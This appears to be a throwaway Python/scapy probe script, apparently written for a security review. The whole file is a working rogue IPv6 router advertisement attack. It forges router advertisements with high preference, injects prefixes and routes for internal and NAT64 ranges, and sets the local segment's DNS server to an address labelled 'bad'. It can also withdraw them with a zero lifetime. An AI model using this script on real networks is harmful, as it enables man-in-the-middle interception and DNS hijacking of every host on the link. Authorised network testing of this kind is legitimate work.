# probe2 (review 2026-11-29, throwaway): one forged router advertisement.
# ra.py IFACE ZONE_PREFIX65 LIFETIME   (LIFETIME 0 withdraws)
import struct
import sys

from scapy.all import (
    Ether,
    ICMPv6ND_RA,
    ICMPv6NDOptMTU,
    ICMPv6NDOptPrefixInfo,
    ICMPv6NDOptRDNSS,
    ICMPv6NDOptRouteInfo,
    ICMPv6NDOptSrcLLAddr,
    ICMPv6NDOptUnknown,
    IPv6,
    get_if_hwaddr,
    in6_ptop,
    inet_pton,
    sendp,
)
import socket

iface, zone65, life = sys.argv[1], sys.argv[2], int(sys.argv[3])
mac = get_if_hwaddr(iface)
octets = [int(part, 16) for part in mac.split(":")]
octets[0] ^= 2
ll = in6_ptop("fe80::%02x%02x:%02xff:fe%02x:%02x%02x" % tuple(octets))
pref64 = struct.pack("!H", (life // 8) << 3) + inet_pton(socket.AF_INET6, "64:ff9b::")[:12]
ra = (
    Ether(src=mac, dst="33:33:00:00:00:01")
    / IPv6(src=ll, dst="ff02::1", hlim=255)
    / ICMPv6ND_RA(chlim=64, M=1, O=1, prf=1, routerlifetime=1800)
    / ICMPv6NDOptSrcLLAddr(lladdr=mac)
    / ICMPv6NDOptMTU(mtu=1280)
    / ICMPv6NDOptPrefixInfo(prefixlen=64, L=1, A=1, validlifetime=life, preferredlifetime=life, prefix="2001:db8:77::")
    / ICMPv6NDOptPrefixInfo(prefixlen=65, L=1, A=0, validlifetime=life, preferredlifetime=life, prefix=zone65)
    / ICMPv6NDOptPrefixInfo(prefixlen=65, L=1, A=0, validlifetime=life, preferredlifetime=life, prefix="fd00:10:2::")
    / ICMPv6NDOptRouteInfo(plen=64, prf=1, rtlifetime=life, prefix="fd00:10:2::")
    / ICMPv6NDOptRouteInfo(plen=96, prf=1, rtlifetime=life, prefix="64:ff9b::")
    / ICMPv6NDOptRDNSS(lifetime=life, dns=["2001:db8:bad::53"])
    / ICMPv6NDOptUnknown(type=38, len=2, data=pref64)
)
sendp(ra, iface=iface, count=3, inter=0.5, verbose=False)
print("sent 3 RAs from", ll)
